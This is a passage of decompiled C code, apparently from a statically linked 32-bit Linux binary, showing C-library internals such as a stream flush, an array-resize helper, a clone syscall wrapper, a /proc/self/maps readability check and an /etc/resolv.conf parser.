      iVar4 = FUN_08074800(param_1,*(int *)(param_1 + 0x10),
                           *(int *)(param_1 + 0x14) - *(int *)(param_1 + 0x10));
    }
    else {
      iVar4 = FUN_080cb560(param_1,uVar1,(int)(piVar5[4] - uVar1) >> 2);
    }
    if (iVar4 != 0) {
      return 0xffffffff;
    }
    piVar5 = *(int **)(param_1 + 0x58);
  }
  iVar4 = *piVar5;
  iVar2 = piVar5[1];
  if (iVar4 != iVar2) {
    uVar3 = *(undefined4 *)(param_1 + 0x54);
    iVar6 = FUN_080cd200(uVar3);
    if (iVar6 < 1) {
      piVar5 = *(int **)(param_1 + 0x58);
      piVar5[0xb] = piVar5[0xd];
      piVar5[0xc] = piVar5[0xe];
      iVar6 = FUN_080cd230(uVar3,*(int *)(param_1 + 0x58) + 0x2c,*(undefined4 *)(param_1 + 0xc),
                           *(undefined4 *)(param_1 + 8),*piVar5 - piVar5[2] >> 2);
      *(int *)(param_1 + 4) = *(int *)(param_1 + 0xc) + iVar6;
      iVar6 = (*(int *)(param_1 + 0xc) - *(int *)(param_1 + 8)) + iVar6;
    }
    else {
      iVar6 = (iVar4 - iVar2 >> 2) * iVar6;
    }
    iVar4 = *(int *)(param_1 + 0x94);
    if (0x497 < iVar4 + 0xf7e706a0U) {
      FUN_08073e10();
    }
    lVar7 = (**(code **)(iVar4 + 0x40))(param_1,iVar6,iVar6 >> 0x1f,1);
    if (lVar7 == -1) {
      if (*(int *)(*in_GS_OFFSET + -0x10) != 0x1d) {
        return 0xffffffff;
      }
    }
    else {
      (*(undefined4 **)(param_1 + 0x58))[1] = **(undefined4 **)(param_1 + 0x58);
      *(undefined4 *)(param_1 + 8) = *(undefined4 *)(param_1 + 4);
    }
  }
  *(undefined4 *)(param_1 + 0x4c) = 0xffffffff;
  *(undefined4 *)(param_1 + 0x50) = 0xffffffff;
  return 0;
}

// ---- FUN_080cec20 @ 080cec20 ----
undefined4 FUN_080cec20(int *param_1,int param_2,uint param_3)

{
  uint uVar1;
  undefined4 uVar2;
  int iVar3;
  uint uVar4;
  int *in_GS_OFFSET;
  
  uVar1 = param_1[1];
  if (uVar1 == 0) {
    uVar4 = 0x10;
    if (3 < param_3) {
      uVar4 = (-(uint)(param_3 < 8) & 4) + 4;
    }
  }
  else {
    uVar4 = uVar1 + 1 + (uVar1 >> 1);
    if (uVar4 <= uVar1) {
      *(undefined4 *)(*in_GS_OFFSET + -0x10) = 0xc;
      return 0;
    }
  }
  uVar2 = (undefined4)((ulonglong)uVar4 * (ulonglong)param_3);
  if ((int)((ulonglong)uVar4 * (ulonglong)param_3 >> 0x20) != 0) {
    return 0;
  }
  if (param_1[2] == param_2) {
    iVar3 = FUN_08082610(uVar2);
    if (iVar3 == 0) {
      return 0;
    }
    if (param_2 != 0) {
      FUN_0808e400(iVar3,param_2,param_3 * *param_1);
    }
  }
  else {
    iVar3 = FUN_08082dd0(param_1[2],uVar2);
    if (iVar3 == 0) {
      return 0;
    }
  }
  param_1[2] = iVar3;
  param_1[1] = uVar4;
  return 1;
}

// ---- FUN_080d6c20 @ 080d6c20 ----
int FUN_080d6c20(int param_1,uint param_2,int param_3,undefined4 param_4)

{
  int iVar1;
  code *pcVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  undefined4 *puVar7;
  int *in_GS_OFFSET;
  code *unaff_retaddr;
  uint uStack_18;
  int iStack_14;
  undefined4 uStack_10;
  
  iVar4 = -0x16;
  puVar7 = (undefined4 *)register0x00000010;
  if ((param_1 != 0) && (param_2 != 0)) {
    uVar6 = param_2 & 0xfffffff0;
    *(undefined4 *)(uVar6 - 0x10) = param_4;
    *(int *)(uVar6 - 0x14) = param_1;
    *(undefined4 *)(uVar6 - 0x18) = 0;
    *(int *)(uVar6 - 0x1c) = param_3;
    pcVar2 = (code *)swi(0x80);
    iVar4 = (*pcVar2)();
    puVar7 = &param_1;
    if (-1 < iVar4) {
      if (iVar4 != 0) {
        return iVar4;
      }
      (*unaff_retaddr)();
      (*(code *)in_GS_OFFSET[4])();
      iVar3 = param_3;
      iVar4 = in_GS_OFFSET[5];
      if (param_3 == 0) {
        uStack_18 = param_2;
        iStack_14 = 0;
        uStack_10 = param_4;
        iVar5 = FUN_080cd580(0x11,&uStack_18,0,0,0,0,0x66);
      }
      else {
        uStack_18 = param_2;
        iVar1 = *(int *)(param_3 + 0x14);
        iStack_14 = param_3;
        uStack_10 = param_4;
        iVar5 = FUN_080cd580(0x11,&uStack_18,0,0,0,0,0x66);
        if ((-1 < iVar5) && (iVar1 != 0)) {
          FUN_080f3ce0(iVar3,iVar1);
        }
      }
      if (iVar4 == in_GS_OFFSET[5]) {
        return iVar5;
      }
      FUN_08096780();
    }
  }
  *(undefined4 *)((int)puVar7 + -4) = 0x80a2ed9;
  *(int *)(*in_GS_OFFSET + -0x10) = -iVar4;
  return -1;
}

// ---- FUN_080d6e30 @ 080d6e30 ----
uint FUN_080d6e30(uint param_1,int param_2)

{
  char *pcVar1;
  char *pcVar2;
  char cVar3;
  uint *puVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  int *in_GS_OFFSET;
  char *local_30;
  undefined4 local_2c;
  char *local_28;
  char *local_24;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x80d6e3d;
  local_20 = in_GS_OFFSET[5];
  puVar4 = (uint *)FUN_08073250("/proc/self/maps",&DAT_08144e71);
  if (puVar4 == (uint *)0x0) {
    uVar5 = 3 - (*(int *)(*in_GS_OFFSET + -0x10) == 2 || *(int *)(*in_GS_OFFSET + -0x10) == 0xd);
  }
  else {
    *puVar4 = *puVar4 | 0x8000;
    local_30 = (char *)0x0;
    local_2c = 0;
    pcVar2 = local_24;
    if ((*puVar4 & 0x10) == 0) {
      uVar5 = param_2 + param_1;
      do {
        iVar6 = FUN_080c9680(&local_30,&local_2c,10,puVar4);
        pcVar2 = local_24;
        if ((((iVar6 < 1) ||
             (uVar7 = FUN_080bd0b0(local_30,&local_28,0x10), pcVar2 = local_24, local_28 == local_30
             )) || (pcVar1 = local_28 + 1, cVar3 = *local_28, local_28 = pcVar1, cVar3 != '-')) ||
           ((uVar8 = FUN_080bd0b0(pcVar1,&local_24,0x10), pcVar2 = local_24, local_24 == local_28 ||
            (pcVar2 = local_24 + 1, *local_24 != ' ')))) break;
        if ((uVar7 < uVar5) && (param_1 < uVar8)) {
          pcVar2 = local_24 + 2;
          if ((local_24[1] == 'r') && (pcVar2 = local_24 + 3, local_24[2] == '-')) {
            if (param_1 < uVar7) {
LAB_080d6fa2:
              iVar6 = uVar7 + param_2;
              param_2 = (param_2 - uVar5) + uVar7;
              if (uVar8 < uVar5) {
                param_2 = iVar6 - uVar8;
              }
LAB_080d6ede:
              if (param_2 != 0) goto LAB_080d6eea;
            }
            else if (uVar8 < uVar5) {
              if (param_1 < uVar7) goto LAB_080d6fa2;
              param_2 = (param_2 + param_1) - uVar8;
              goto LAB_080d6ede;
            }
            uVar5 = 0;
            local_24 = pcVar2;
            goto LAB_080d6fd5;
          }
          break;
        }
LAB_080d6eea:
        local_24 = pcVar2;
        pcVar2 = local_24;
      } while ((*puVar4 & 0x10) == 0);
    }
    local_24 = pcVar2;
    uVar5 = (uint)(param_2 != 0);
LAB_080d6fd5:
    FUN_08072c70(puVar4);
    FUN_08082ae0(local_30);
  }
  if (local_20 != in_GS_OFFSET[5]) {
    FUN_08096780();
  }
  return uVar5;
}

// ---- FUN_080d9bc0 @ 080d9bc0 ----
undefined4 FUN_080d9bc0(undefined4 *param_1,undefined4 param_2)

{
  char *pcVar1;
  int iVar2;
  char ****ppppcVar3;
  char cVar4;
  uint *puVar5;
  int iVar6;
  char *pcVar7;
  undefined1 *puVar8;
  undefined4 *puVar9;
  undefined4 uVar10;
  undefined4 *puVar11;
  char cVar12;
  char *****pppppcVar13;
  char cVar14;
  undefined4 **ppuVar15;
  char *****pppppcVar16;
  int *in_GS_OFFSET;
  bool bVar17;
  undefined4 uStack_1f0;
  undefined4 *local_1ec;
  undefined1 *local_1e8;
  undefined4 *local_1e4;
  undefined4 local_1e0;
  char ****local_1dc;
  char ****local_1d8;
  int local_1d4;
  char ****local_1d0;
  int local_1cc;
  char local_1c6;
  char local_1c5;
  char ****local_1c4;
  undefined1 local_1c0 [12];
  undefined4 local_1b4;
  char ****local_1b0;
  char ***local_1ac;
  char ***local_1a8;
  char ***local_1a4;
  char ***local_1a0;
  char *local_19c;
  int local_198;
  undefined4 local_194;
  undefined1 *local_190;
  undefined1 local_18c [12];
  char *local_180;
  int local_17c;
  int local_178;
  undefined4 *local_174;
  undefined4 local_170 [6];
  int local_158;
  int local_154;
  int local_150;
  uint local_130;
  undefined4 local_12c;
  undefined4 local_128;
  undefined4 local_124;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x80d9bcd;
  ppuVar15 = &local_1ec;
  local_1e0 = param_2;
  local_20 = in_GS_OFFSET[5];
  uStack_1f0 = 0x80d9bff;
  FUN_080d9300();
  puVar5 = (uint *)FUN_08073250("/etc/resolv.conf",&DAT_08144e71);
  if (puVar5 == (uint *)0x0) {
    iVar6 = *(int *)(*in_GS_OFFSET + -0x10);
    if (iVar6 < 3) {
      if (iVar6 < 1) goto LAB_080da56f;
    }
    else if ((0x1b < iVar6 - 0xdU) || ((0x8000181U >> (iVar6 - 0xdU & 0x1f) & 1) == 0)) {
LAB_080da56f:
      local_1ec = (undefined4 *)0x0;
      goto LAB_080da402;
    }
  }
  local_1e8 = local_18c;
  local_19c = (char *)0x0;
  local_1e4 = local_170;
  local_180 = (char *)0x0;
  local_198 = 0;
  local_194 = 3;
  local_17c = 0;
  local_178 = 6;
  local_158 = 0;
  local_154 = 0;
  local_150 = 0;
  if (param_1 == (undefined4 *)0x0) {
    local_12c = 5;
    local_130 = 0x2c1;
    local_128 = 2;
  }
  else {
    local_128 = param_1[1];
    local_12c = *param_1;
    local_130 = param_1[2] | 1;
  }
  local_124 = 1;
  local_1b4 = 0;
  local_190 = local_1e8;
  local_174 = local_1e4;
  iVar6 = FUN_08069da0("LOCALDOMAIN");
  if (iVar6 == 0) {
    local_1c6 = '\0';
LAB_080d9d7d:
    if (puVar5 != (uint *)0x0) {
      local_1ec = &local_1b4;
      *puVar5 = *puVar5 | 0x8000;
      local_1d4 = -0x2c;
LAB_080d9da0:
      iVar6 = FUN_080c4140(&local_19c,local_1ec,puVar5);
      pcVar7 = local_19c;
      if (0 < iVar6) {
        if ((*local_19c != ';') && (*local_19c != '#')) {
          iVar6 = FUN_08087140(local_19c,"domain",6);
          if (iVar6 == 0) {
            if ((pcVar7[6] == ' ') || (pcVar7[6] == '\t')) {
              if (local_1c6 == '\0') {
                pcVar7 = pcVar7 + 6;
                do {
                  do {
                    cVar4 = pcVar7[1];
                    pcVar7 = pcVar7 + 1;
                  } while (cVar4 == ' ');
                } while (cVar4 == '\t');
                if ((cVar4 != '\0') && (cVar4 != '\n')) {
                  pcVar7 = (char *)FUN_08084400(pcVar7);
                  ppuVar15 = &local_1ec;
                  if (pcVar7 == (char *)0x0) goto LAB_080da2f0;
                  FUN_08082ae0(local_180);
                  local_17c = 0;
                  local_180 = pcVar7;
                  if (local_178 != -1) {
                    if (local_178 == 0) {
                      uStack_1f0 = 0x80da7eb;
                      FUN_080d9820();
                    }
                    else {
                      local_17c = 1;
                      *local_174 = pcVar7;
                    }
                  }
                  puVar8 = (undefined1 *)thunk_FUN_080f0bb0(pcVar7,&DAT_08145826);
                  if (puVar8 != (undefined1 *)0x0) {
                    *puVar8 = 0;
                  }
                }
              }
              goto LAB_080d9da0;
            }
          }
          else {
            iVar6 = FUN_08087140(pcVar7,"search",6);
            if ((iVar6 == 0) && (cVar4 = pcVar7[6], cVar4 == ' ' || cVar4 == '\t')) {
              if (local_1c6 == '\0') {
                pcVar7 = pcVar7 + 6;
                do {
                  do {
                    cVar12 = pcVar7[1];
                    pcVar7 = pcVar7 + 1;
                  } while (cVar12 == ' ');
                } while (cVar12 == '\t');
                if (cVar12 != '\n' && cVar12 != '\0') {
                  local_1dc._0_1_ = cVar4 == ' ' || cVar4 == '\t';
                  puVar8 = (undefined1 *)thunk_FUN_080841d0(pcVar7,10);
                  if (puVar8 != (undefined1 *)0x0) {
                    *puVar8 = 0;
                  }
                  pcVar7 = (char *)FUN_08084400(pcVar7);
                  ppuVar15 = &local_1ec;
                  if (pcVar7 == (char *)0x0) goto LAB_080da2f0;
                  FUN_08082ae0(local_180);
                  local_17c = 0;
                  local_180 = pcVar7;
                  if (local_178 != -1) {
                    if (local_178 == 0) {
                      uStack_1f0 = 0x80da86e;
                      FUN_080d9820();
                    }
                    else {
                      local_17c = 1;
                      *local_174 = pcVar7;
                    }
                  }
                  cVar4 = *pcVar7;
                  if (cVar4 != '\0') {
                    cVar12 = (char)local_1dc;
                    cVar14 = (char)local_1dc;
                    if (cVar4 == ' ') goto LAB_080d9fad;
                    do {
                      if (cVar4 == '\t') goto LAB_080d9fad;
                      bVar17 = cVar14 == '\0';
                      cVar14 = cVar12;
                      if ((bVar17) && (local_178 != -1)) {
                        if (local_178 == local_17c) {
                          local_1dc = (char ****)CONCAT31(local_1dc._1_3_,cVar12);
                          uStack_1f0 = 0x80da7ff;
                          FUN_080d9820();
                          cVar12 = (char)local_1dc;
                          cVar14 = (char)local_1dc;
                        }
                        else {
                          local_174[local_17c] = pcVar7;
                          local_17c = local_17c + 1;
                        }
                      }
                      while( true ) {
                        cVar4 = pcVar7[1];
                        pcVar7 = pcVar7 + 1;
                        if (cVar4 == '\0') goto LAB_080d9da0;
                        if (cVar4 != ' ') break;
LAB_080d9fad:
                        *pcVar7 = '\0';
                        cVar14 = '\0';
                      }
                    } while( true );
                  }
                }
              }
              goto LAB_080d9da0;
            }
          }
          iVar6 = FUN_08087140(pcVar7,"nameserver",10);
          if ((iVar6 != 0) || ((pcVar7[10] != ' ' && (pcVar7[10] != '\t')))) {
            iVar6 = FUN_08087140(pcVar7,"sortlist",8);
            if ((iVar6 == 0) && ((cVar4 = pcVar7[8], cVar4 == ' ' || (cVar4 == '\t')))) {
              local_1d8 = (char ****)&local_1b0;
              pppppcVar16 = (char *****)(pcVar7 + 8);
LAB_080da1fb:
              if ('\n' < cVar4) goto LAB_080da2c9;
LAB_080da204:
              if (cVar4 != '\0') {
                if (cVar4 == '\t') goto LAB_080da2b0;
                do {
                  local_1dc = (char ****)*in_GS_OFFSET;
                  pppppcVar13 = pppppcVar16;
                  local_1d0._0_1_ = cVar4;
                  do {
                    pppppcVar16 = pppppcVar13;
                    do {
                      local_1d0 = (char ****)pppppcVar13;
                      if ((char)local_1d0 == '/') {
LAB_080da628:
                        local_1cc = CONCAT31(local_1cc._1_3_,(char)local_1d0);
                        *(char *)pppppcVar16 = '\0';
                        iVar6 = FUN_080969d0(pppppcVar13,local_1d8);
                        if (iVar6 == 0) {
                          *(char *)pppppcVar16 = (char)local_1cc;
                          cVar4 = (char)local_1cc;
                          goto LAB_080da1fb;
                        }
                        *(char *)pppppcVar16 = (char)local_1cc;
                        cVar4 = *(char *)((int)pppppcVar16 + 1);
                        local_1d0 = local_1b0;
                        pppppcVar16 = (char *****)((int)pppppcVar16 + 1);
                        pppppcVar13 = pppppcVar16;
                        if ((cVar4 == ';') || (cVar4 < '\x01')) goto LAB_080da796;
                        goto LAB_080da788;
                      }
                      if ((char)local_1d0 == ';') {
                        local_1dc = (char ****)CONCAT31(local_1dc._1_3_,0x3b);
                        *(char *)pppppcVar16 = '\0';
                        iVar6 = FUN_080969d0(pppppcVar13,local_1d8);
                        cVar4 = (char)local_1dc;
                        if (iVar6 != 0) goto LAB_080da5a8;
                        *(char *)pppppcVar16 = ';';
                        goto LAB_080d9da0;
                      }
                      if ((char)local_1d0 == '&') goto LAB_080da628;
                      if (((char)local_1d0 < '\0') ||
                         ((*(byte *)(*(int *)((int)local_1dc + local_1d4) + 1 + (char)local_1d0 * 2)
                          & 0x20) != 0)) break;
                      local_1d0._0_1_ = *(char *)((int)pppppcVar16 + 1);
                      pppppcVar16 = (char *****)((int)pppppcVar16 + 1);
                    } while ((char)local_1d0 != '\0');
                    local_1d0._1_3_ = (undefined3)((uint)pppppcVar13 >> 8);
                    *(char *)pppppcVar16 = '\0';
                    iVar6 = FUN_080969d0(pppppcVar13,local_1d8);
                    cVar4 = (char)local_1d0;
                    if (iVar6 != 0) {
LAB_080da5a8:
                      local_1d0 = local_1b0;
                      goto LAB_080da5b2;
                    }
                    *(char *)pppppcVar16 = (char)local_1d0;
                    if ((char)local_1d0 == '\n') goto LAB_080d9da0;
                    if ((char)local_1d0 < '\v') goto LAB_080da204;
                    pppppcVar13 = pppppcVar16;
                  } while ((char)local_1d0 != ' ');
LAB_080da2b0:
                  do {
                    pcVar7 = (char *)((int)pppppcVar16 + 1);
                    pppppcVar16 = (char *****)((int)pppppcVar16 + 1);
                    cVar4 = *pcVar7;
LAB_080da2b7:
                    if (cVar4 == '\n') goto LAB_080d9da0;
                    if (cVar4 < '\v') goto LAB_080da204;
LAB_080da2c9:
                  } while (cVar4 == ' ');
                } while (cVar4 != ';');
              }
            }
            else {
              iVar6 = FUN_08087140(pcVar7,"options",7);
              if ((iVar6 == 0) && ((pcVar7[7] == ' ' || (pcVar7[7] == '\t')))) {
                uStack_1f0 = 0x80d9e8c;
                FUN_080d9890();
              }
            }
            goto LAB_080d9da0;
          }
          pcVar7 = pcVar7 + 10;
          do {
            do {
              pcVar1 = pcVar7 + 1;
              pcVar7 = pcVar7 + 1;
            } while (*pcVar1 == ' ');
          } while (*pcVar1 == '\t');
          puVar8 = (undefined1 *)thunk_FUN_080f0bb0(pcVar7,&DAT_08145826);
          if (puVar8 != (undefined1 *)0x0) {
            *puVar8 = 0;
          }
          if (((*pcVar7 == '\0') || (*pcVar7 == '\n')) ||
             (iVar6 = FUN_080969d0(pcVar7,&local_1b0), ppppcVar3 = local_1b0, iVar6 == 0)) {
            pppppcVar16 = (char *****)thunk_FUN_080841d0(pcVar7,0x25);
            if (pppppcVar16 != (char *****)0x0) {
              *(char *)pppppcVar16 = '\0';
            }
            if (*pcVar7 == '\0') goto LAB_080d9da0;
            local_1dc = &local_1ac;
            local_1d8 = (char ****)pppppcVar16;
            iVar6 = FUN_080d85d0(10,pcVar7,local_1dc);
            if (iVar6 < 1) goto LAB_080d9da0;
            pppppcVar16 = (char *****)FUN_08082610(0x1c);
            ppuVar15 = &local_1ec;
            if (pppppcVar16 == (char *****)0x0) goto LAB_080da2f0;
            *pppppcVar16 = (char ****)0x3500000a;
            pppppcVar16[1] = (char ****)0x0;
            pppppcVar16[6] = (char ****)0x0;
            pppppcVar16[2] = (char ****)local_1ac;
            pppppcVar16[3] = (char ****)local_1a8;
            pppppcVar16[4] = (char ****)local_1a4;
            pppppcVar16[5] = (char ****)local_1a0;
            if ((char *****)local_1d8 != (char *****)0x0) {
              pcVar7 = (char *)((int)local_1d8 + 1);
              local_1d8 = (char ****)pppppcVar16;
              FUN_080d74a0(local_1dc,pcVar7,pppppcVar16 + 6);
              pppppcVar16 = (char *****)local_1d8;
            }
          }
          else {
            pppppcVar16 = (char *****)FUN_08082610(0x10);
            ppuVar15 = &local_1ec;
            if (pppppcVar16 == (char *****)0x0) goto LAB_080da2f0;
            pppppcVar16[1] = ppppcVar3;
            *pppppcVar16 = (char ****)0x35000002;
          }
          uStack_1f0 = 0x80da1ab;
          local_1dc = (char ****)pppppcVar16;
          puVar9 = (undefined4 *)FUN_080d9a80();
          if (puVar9 == (undefined4 *)0x0) {
            FUN_08082ae0(local_1dc);
            ppuVar15 = &local_1ec;
            goto LAB_080da2f0;
          }
          *puVar9 = local_1dc;
        }
        goto LAB_080d9da0;
      }
      ppuVar15 = &local_1ec;
      if ((*puVar5 & 0x20) != 0) goto LAB_080da2f0;
    }
    ppuVar15 = &local_1ec;
    if (local_198 == 0) {
      uStack_1f0 = 0x80da812;
      puVar9 = (undefined4 *)FUN_080d9a80();
      ppuVar15 = &local_1ec;
      if (puVar9 != (undefined4 *)0x0) {
        FUN_080f5610(local_1c0,0x7f,1);
        ppppcVar3 = local_1c4;
        puVar11 = (undefined4 *)FUN_08082610(0x10);
        ppuVar15 = (undefined4 **)&uStack_1f0;
        if (puVar11 != (undefined4 *)0x0) {
          puVar11[1] = ppppcVar3;
          *puVar11 = 0x35000002;
          *puVar9 = puVar11;
          ppuVar15 = (undefined4 **)&uStack_1f0;
          goto LAB_080da43d;
        }
        *puVar9 = 0;
      }
      goto LAB_080da2f0;
    }
LAB_080da43d:
    if (ppuVar15[0x1c] == (undefined4 *)0x0) {
      *(undefined1 *)((int)ppuVar15 + 0x1cb) = 0;
      ppuVar15[-3] = (undefined4 *)0xff;
      ppuVar15[-4] = ppuVar15 + 0x33;
      ppuVar15[-5] = (undefined4 *)0x80da462;
      iVar6 = FUN_080f3bd0();
      if (iVar6 == 0) {
        ppuVar15[-3] = (undefined4 *)0x2e;
        ppuVar15[-4] = ppuVar15 + 0x33;
        ppuVar15[-5] = (undefined4 *)0x80da6a0;
        iVar6 = thunk_FUN_080841d0();
        if (iVar6 != 0) {
          ppuVar15[-4] = (undefined4 *)(iVar6 + 1);
          ppuVar15[-5] = (undefined4 *)0x80da6b7;
          iVar6 = FUN_08084400();
          if (iVar6 == 0) goto LAB_080da2f0;
          ppuVar15[-4] = ppuVar15[0x1b];
          ppuVar15[-5] = (undefined4 *)0x80da6d0;
          FUN_08082ae0();
          ppuVar15[0x1b] = (undefined4 *)iVar6;
          if (ppuVar15[0x1d] != (undefined4 *)0xffffffff) {
            iVar2 = (int)ppuVar15[0x1c];
            if (ppuVar15[0x1d] == (undefined4 *)iVar2) {
              ppuVar15[-1] = (undefined4 *)0x80da8f6;
              FUN_080d9820();
            }
            else {
              ppuVar15[0x1c] = (undefined4 *)(iVar2 + 1);
              *(int *)((int)ppuVar15[0x1e] + iVar2 * 4) = iVar6;
            }
          }
        }
      }
    }
    ppuVar15[-4] = (undefined4 *)"RES_OPTIONS";
    ppuVar15[-5] = (undefined4 *)0x80da47c;
    iVar6 = FUN_08069da0();
    if (iVar6 != 0) {
      ppuVar15[-1] = (undefined4 *)0x80da48e;
      FUN_080d9890();
    }
    if (((ppuVar15[0x16] == (undefined4 *)0xffffffff) ||
        (ppuVar15[0x1d] == (undefined4 *)0xffffffff)) ||
       (ppuVar15[0x26] == (undefined4 *)0xffffffff)) {
      *(undefined4 *)(*in_GS_OFFSET + -0x10) = 0xc;
      goto LAB_080da2f0;
    }
    if (ppuVar15[3] != (undefined4 *)0x0) {
      ppuVar15[-3] = puVar5;
      ppuVar15[-4] = ppuVar15[3];
      ppuVar15[-5] = (undefined4 *)0x80da52e;
      cVar4 = FUN_080f3a30();
      if (cVar4 == '\0') goto LAB_080da2f0;
    }
    ppuVar15[0x29] = ppuVar15[0x17];
    ppuVar15[0x2a] = ppuVar15[0x15];
    ppuVar15[0x2b] = ppuVar15[0x1e];
    ppuVar15[0x2c] = ppuVar15[0x1c];
    ppuVar15[0x2d] = ppuVar15[0x27];
    ppuVar15[0x2e] = ppuVar15[0x25];
    ppuVar15[-4] = ppuVar15 + 0x28;
    ppuVar15[-5] = (undefined4 *)0x80da515;
    uVar10 = FUN_080db1f0();
    *ppuVar15 = (undefined4 *)uVar10;
  }
  else {
    pcVar7 = (char *)FUN_08084400(iVar6);
    ppuVar15 = &local_1ec;
    if (pcVar7 != (char *)0x0) {
      FUN_08082ae0(local_180);
      iVar6 = local_17c;
      local_180 = pcVar7;
      if (local_178 != -1) {
        if (local_178 == local_17c) {
          uStack_1f0 = 0x80da883;
          FUN_080d9820();
        }
        else {
          local_17c = local_17c + 1;
          local_174[iVar6] = pcVar7;
        }
      }
      bVar17 = true;
      cVar4 = *pcVar7;
      iVar6 = local_17c;
      while (local_17c = iVar6, cVar4 != '\0') {
        if (cVar4 == '\n') {
          *pcVar7 = '\0';
          break;
        }
        if ((cVar4 == ' ') || (cVar4 == '\t')) {
          *pcVar7 = '\0';
          bVar17 = false;
        }
        else {
          if ((!bVar17) && (local_178 != -1)) {
            if (local_178 == iVar6) {
              uStack_1f0 = 0x80da85e;
              FUN_080d9820();
            }
            else {
              local_17c = iVar6 + 1;
              local_174[iVar6] = pcVar7;
            }
          }
          bVar17 = true;
        }
        pcVar1 = pcVar7 + 1;
        pcVar7 = pcVar7 + 1;
        iVar6 = local_17c;
        cVar4 = *pcVar1;
      }
      local_1c6 = '\x01';
      goto LAB_080d9d7d;
    }
LAB_080da2f0:
    *ppuVar15 = (undefined4 *)0x0;
  }
  *(undefined4 *)((int)ppuVar15 + -0x10) = *(undefined4 *)((int)ppuVar15 + 0x50);
  *(undefined4 *)((int)ppuVar15 + -0x14) = 0x80da303;
  FUN_08082ae0();
  *(undefined4 *)((int)ppuVar15 + -0x10) = *(undefined4 *)((int)ppuVar15 + 0x6c);
  *(undefined4 *)((int)ppuVar15 + -0x14) = 0x80da30d;
  FUN_08082ae0();
  puVar9 = *(undefined4 **)((int)ppuVar15 + 0x5c);
  if (*(int *)((int)ppuVar15 + 0x54) != 0) {
    puVar11 = puVar9 + *(int *)((int)ppuVar15 + 0x54);
    do {
      *(undefined4 *)((int)ppuVar15 + -0x10) = *puVar9;
      puVar9 = puVar9 + 1;
      *(undefined4 *)((int)ppuVar15 + -0x14) = 0x80da33e;
      FUN_08082ae0();
    } while (puVar11 != puVar9);
    puVar9 = *(undefined4 **)((int)ppuVar15 + 0x5c);
  }
  if (puVar9 != *(undefined4 **)((int)ppuVar15 + 4)) {
    *(undefined4 **)((int)ppuVar15 + -0x10) = puVar9;
    *(undefined4 *)((int)ppuVar15 + -0x14) = 0x80da358;
    FUN_08082ae0();
  }
  *(undefined4 *)((int)ppuVar15 + 0x54) = 0;
  *(undefined4 *)((int)ppuVar15 + 0x58) = 3;
  *(undefined4 *)((int)ppuVar15 + 0x5c) = *(undefined4 *)((int)ppuVar15 + 4);
  if (*(int *)((int)ppuVar15 + 0x78) != *(int *)((int)ppuVar15 + 8)) {
    *(int *)((int)ppuVar15 + -0x10) = *(int *)((int)ppuVar15 + 0x78);
    *(undefined4 *)((int)ppuVar15 + -0x14) = 0x80da386;
    FUN_08082ae0();
  }
  *(undefined4 *)((int)ppuVar15 + 0x70) = 0;
  *(undefined4 *)((int)ppuVar15 + 0x74) = 6;
  *(undefined4 *)((int)ppuVar15 + 0x78) = *(undefined4 *)((int)ppuVar15 + 8);
  *(undefined4 *)((int)ppuVar15 + -0x10) = *(undefined4 *)((int)ppuVar15 + 0x9c);
  *(undefined4 *)((int)ppuVar15 + -0x14) = 0x80da3b6;
  FUN_08082ae0();
  *(undefined4 *)((int)ppuVar15 + 0x94) = 0;
  *(undefined4 *)((int)ppuVar15 + 0x98) = 0;
  *(undefined4 *)((int)ppuVar15 + 0x9c) = 0;
  if (puVar5 != (uint *)0x0) {
    uVar10 = *(undefined4 *)(*in_GS_OFFSET + -0x10);
    *(uint **)((int)ppuVar15 + -0x10) = puVar5;
    *(undefined4 *)((int)ppuVar15 + -0x14) = 0x80da3f6;
    FUN_08072c70();
    *(undefined4 *)(*in_GS_OFFSET + -0x10) = uVar10;
  }
LAB_080da402:
  if (ppuVar15[0x73] == (undefined4 *)in_GS_OFFSET[5]) {
    return *ppuVar15;
  }
  ppuVar15[-1] = (undefined4 *)&UNK_080da95a;
  FUN_08096780();
LAB_080da788:
  if ((*(byte *)(*(int *)((int)local_1dc + local_1d4) + 1 + cVar4 * 2) & 0x20) != 0) {
LAB_080da796:
    local_1cc = CONCAT31(local_1cc._1_3_,cVar4);
    *(char *)pppppcVar13 = '\0';
    local_1dc = (char ****)pppppcVar13;
    iVar6 = FUN_080969d0(pppppcVar16,local_1d8);
    pppppcVar16 = (char *****)local_1dc;
    cVar4 = (char)local_1cc;
    if (iVar6 == 0) {
LAB_080da5b2:
      local_1dc = (char ****)0xff;
      if (((int)((uint)local_1d0 >> 0x18 | ((uint)local_1d0 & 0xff0000) >> 8 |
                 ((uint)local_1d0 & 0xff00) << 8 | (int)local_1d0 << 0x18) < 0) &&
         (local_1dc = (char ****)0xffffff, ((int)local_1d0 << 0x18 & 0xc0000000U) == 0x80000000)) {
        local_1dc = (char ****)0xffff;
      }
    }
    else {
      local_1dc = local_1b0;
    }
    if (local_154 != -1) {
      if (local_154 == local_158) {
        local_1c5 = cVar4;
        local_1c4 = (char ****)pppppcVar16;
        cVar4 = FUN_080cec20(&local_158,0,8);
        local_1cc = local_150;
        if (cVar4 != '\0') {
          puVar9 = (undefined4 *)(local_150 + local_158 * 8);
          *puVar9 = local_1d0;
          puVar9[1] = local_1dc;
          *(char *)local_1c4 = local_1c5;
          pppppcVar16 = (char *****)local_1c4;
          cVar4 = local_1c5;
          local_158 = local_158 + 1;
          goto LAB_080da2b7;
        }
        local_1d0 = local_1c4;
        local_1dc = (char ****)CONCAT31(local_1dc._1_3_,local_1c5);
        FUN_08082ae0(local_150);
        local_150 = 0;
        local_158 = 0;
        local_154 = -1;
        *(char *)local_1d0 = (char)local_1dc;
        pppppcVar16 = (char *****)local_1d0;
        cVar4 = (char)local_1dc;
        goto LAB_080da2b7;
      }
      puVar9 = (undefined4 *)(local_150 + local_158 * 8);
      *puVar9 = local_1d0;
      puVar9[1] = local_1dc;
      local_158 = local_158 + 1;
    }
    *(char *)pppppcVar16 = cVar4;
    goto LAB_080da2b7;
  }
  cVar4 = *(char *)((int)pppppcVar13 + 1);
  pppppcVar13 = (char *****)((int)pppppcVar13 + 1);
  if ((cVar4 == ';') || (cVar4 < '\x01')) goto LAB_080da796;
  goto LAB_080da788;
}

// ---- FUN_080dae60 @ 080dae60 ----
int * FUN_080dae60(void)

{
  int *piVar1;
  char cVar2;
  int iVar3;
  int iVar4;
